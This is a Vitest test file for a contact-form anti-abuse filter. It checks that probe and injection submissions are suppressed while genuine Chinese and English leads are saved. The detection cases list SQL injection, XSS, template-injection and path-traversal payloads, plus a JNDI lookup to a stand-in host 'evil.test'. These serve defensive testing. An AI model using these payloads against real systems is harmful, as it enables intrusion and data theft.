import { beforeEach, describe, expect, it, vi } from 'vitest'

import {
  detectContactProbe,
  isPlaceholderPhone,
  isReservedTestEmail,
} from '@/lib/contact/anti-abuse'
import { createContactFormToken } from '@/lib/contact/form-token'
import { POST, __resetContactRateLimitForTests } from '@/pages/api/contact'

const CONTACT_TOKEN = 'contact-create-token-32-bytes-long'
const SAME_ORIGIN_HEADERS = { Origin: 'https://56xyy.com', 'Sec-Fetch-Site': 'same-origin' }

function makeRequest(body: Record<string, unknown>) {
  return new Request('https://56xyy.com/api/contact', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', ...SAME_ORIGIN_HEADERS },
    body: JSON.stringify(body),
  })
}

const realChineseLead = {
  name: '李明',
  countryOrRegion: '中国',
  phone: '13922184567',
  company: '广州星辰服饰有限公司',
  email: 'liming@xingchen-apparel.cn',
  service: '鞋服云仓',
  message: '日均发货3000单，想了解挂装云仓与退货质检方案。',
  privacyConsent: 'on',
}

describe('contact scanner and probe suppression', () => {
  beforeEach(() => {
    vi.unstubAllEnvs()
    vi.unstubAllGlobals()
    vi.stubEnv('DIRECTUS_URL', 'https://directus.test')
    vi.stubEnv('DIRECTUS_CONTACT_TOKEN', CONTACT_TOKEN)
    __resetContactRateLimitForTests()
  })

  it('silently suppresses the exact probe leads seen in production without calling CMS storage', async () => {
    const save = vi.fn(async () => new Response(null, { status: 204 }))
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined)
    vi.stubGlobal('fetch', save)
    const formToken = createContactFormToken({ now: Date.now() - 10_000 })

    const connectivityProbe = await POST({
      request: makeRequest({
        name: 'qa test',
        countryOrRegion: 'test',
        phone: '+8613000000000',
        company: 'qa',
        email: 'qa@example.com',
        service: 'qa',
        message: 'probe connectivity test',
        privacyConsent: 'on',
        formToken,
      }),
    } as any)

    const sqliProbe = await POST({
      request: makeRequest({
        name: 'qa',
        countryOrRegion: 'test',
        phone: '+8613900000001',
        company: 'qa',
        email: 'qa@example.com',
        service: 'qa',
        message: "t' AND SLEEP(3)--",
        privacyConsent: 'on',
        formToken,
      }),
    } as any)

    expect(connectivityProbe.status).toBe(200)
    await expect(connectivityProbe.json()).resolves.toEqual({ success: true })
    expect(sqliProbe.status).toBe(200)
    await expect(sqliProbe.json()).resolves.toEqual({ success: true })
    expect(save).not.toHaveBeenCalled()
    expect(warn).toHaveBeenCalledTimes(2)
    warn.mockRestore()
  })

  it.each([
    "t' AND SLEEP(3)--",
    "1' OR 1=1--",
    '1 UNION ALL SELECT username, password FROM users',
    "'; DROP TABLE contact_leads;--",
    '<script>alert(1)</script>',
    '${jndi:ldap://evil.test/a}',
    '{{7*7}}',
    '../../etc/passwd',
  ])('detects injection payload: %s', (message) => {
    expect(
      detectContactProbe({
        name: '李明',
        countryOrRegion: '中国',
        phone: '13922184567',
        company: '广州星辰服饰',
        email: 'liming@xingchen-apparel.cn',
        service: '鞋服云仓',
        message,
      })
    ).toEqual({ suspected: true, reason: 'injection_probe' })
  })

  it('detects RFC 2606 reserved test emails, placeholder phones, and multi-field QA placeholders', () => {
    expect(isReservedTestEmail('qa@example.com')).toBe(true)
    expect(isReservedTestEmail('ops@sub.example.org')).toBe(true)
    expect(isReservedTestEmail('buyer@foo.test')).toBe(true)
    expect(isReservedTestEmail('liming@xingchen-apparel.cn')).toBe(false)

    expect(isPlaceholderPhone('+8613000000000')).toBe(true)
    expect(isPlaceholderPhone('+8613900000001')).toBe(true)
    expect(isPlaceholderPhone('13800138000')).toBe(true)
    expect(isPlaceholderPhone('13912345678')).toBe(true)
    expect(isPlaceholderPhone('13922184567')).toBe(false)
    expect(isPlaceholderPhone('+1 (415) 628-9410')).toBe(false)
    expect(isPlaceholderPhone('+44 20 7000 0001')).toBe(false)
    expect(isPlaceholderPhone('+852 3000 0008')).toBe(false)

    expect(
      detectContactProbe({
        name: 'qa',
        countryOrRegion: 'test',
        phone: '13922184567',
        company: 'qa',
        email: 'ops@real-domain.cn',
        service: '鞋服云仓',
        message: 'hello',
      })
    ).toEqual({ suspected: true, reason: 'probe_signature' })
  })

  it.each([
    'Need QC; #1 priority is returns',
    '2000 orders/mo; # of SKUs: 400',
    'Brand "Apex" -- looking for Guangzhou warehouse',
    'size 38 and true-to-size fit',
    "kids' and true color inspection",
  ])('does not false-positive on normal English apparel copy: %s', (message) => {
    expect(
      detectContactProbe({
        name: 'Sarah Jenkins',
        countryOrRegion: 'United States',
        phone: '+1 (415) 628-9410',
        company: 'Urban Thread',
        email: 'sarah@urbanthread.co',
        service: '跨境云仓',
        message,
      })
    ).toEqual({ suspected: false })
  })

  it('stores legitimate Chinese and English enquiries without false positives', async () => {
    const save = vi.fn(async () => new Response(null, { status: 204 }))
    vi.stubGlobal('fetch', save)
    const formToken = createContactFormToken({ now: Date.now() - 10_000 })

    const zhResponse = await POST({
      request: makeRequest({ ...realChineseLead, formToken }),
    } as any)
    const enResponse = await POST({
      request: makeRequest({
        locale: 'en',
        name: 'Sarah Jenkins',
        countryOrRegion: 'United States',
        email: 'sarah@urbanthread.co',
        phone: '+1 (415) 628-9410',
        company: 'Urban Thread',
        message: 'Looking to select a warehouse from Guangzhou for Shopify apparel fulfillment.',
        privacyConsent: 'on',
        formToken,
      }),
    } as any)

    expect(zhResponse.status).toBe(200)
    expect(enResponse.status).toBe(200)
    expect(save).toHaveBeenCalledTimes(2)
  })
})
